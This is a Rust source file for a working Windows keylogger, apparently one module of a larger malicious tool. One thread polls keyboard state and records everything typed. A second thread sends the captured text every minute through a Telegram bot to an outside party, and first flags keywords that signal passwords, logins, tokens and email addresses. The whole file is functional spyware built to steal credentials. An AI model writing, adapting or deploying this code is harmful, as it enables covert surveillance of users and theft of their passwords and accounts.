use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;
use windows::Win32::UI::Input::KeyboardAndMouse::{GetAsyncKeyState, GetKeyState, VK_SHIFT};
use reqwest::blocking::Client;
use crate::telegram::send_message;

pub fn start_keylogger(client: Client) {
    let buffer = Arc::new(Mutex::new(String::new()));
    let buf_clone = Arc::clone(&buffer);

    thread::spawn(move || loop {
        let shift_down = unsafe { (GetKeyState(VK_SHIFT.0 as i32) as u16) & 0x8000 != 0 };
        for key in 8u8..=255u8 {
            unsafe {
                if GetAsyncKeyState(key as i32) & 1 != 0 {
                    let mut buf = buf_clone.lock().unwrap();
                    match key as u16 {
                        0x0D => buf.push('\n'),
                        0x08 => { buf.pop(); },
                        0x20 => buf.push(' '),
                        0x30..=0x39 => {
                            let c = if shift_down {
                                b")!@#$%^&*("[key as usize - 0x30] as char
                            } else { key as char };
                            buf.push(c);
                        }
                        0x41..=0x5A => {
                            let c = if shift_down { key as char } else { (key + 0x20) as char };
                            buf.push(c);
                        }
                        _ => {
                            if let Some(c) = char::from_u32(key as u32) {
                                if c.is_ascii_graphic() { buf.push(c); }
                            }
                        }
                    }
                }
            }
        }
        thread::sleep(Duration::from_millis(50));
    });

    // sender thread — sends buffer every 60s with pattern search
    thread::spawn(move || loop {
        thread::sleep(Duration::from_secs(60));
        let mut buf = buffer.lock().unwrap();
        if !buf.is_empty() {
            let mut text = format!("Keylog:\n{}", *buf);
            // #46: pattern search — highlight suspicious keywords
            let lower = text.to_lowercase();
            let patterns = ["password", "passwd", "pass", "pwd", "login",
                            "пароль", "логин", "token", "secret", "key",
                            "@gmail", "@mail", "@yandex", "@outlook"];
            let mut found: Vec<&str> = Vec::new();
            for p in patterns {
                if lower.contains(p) {
                    found.push(p);
                }
            }
            if !found.is_empty() {
                text.push_str(&format!("\n\n[!] Patterns found: {}", found.join(", ")));
            }
            let _ = send_message(&client, &text);
            buf.clear();
        }
    });
}
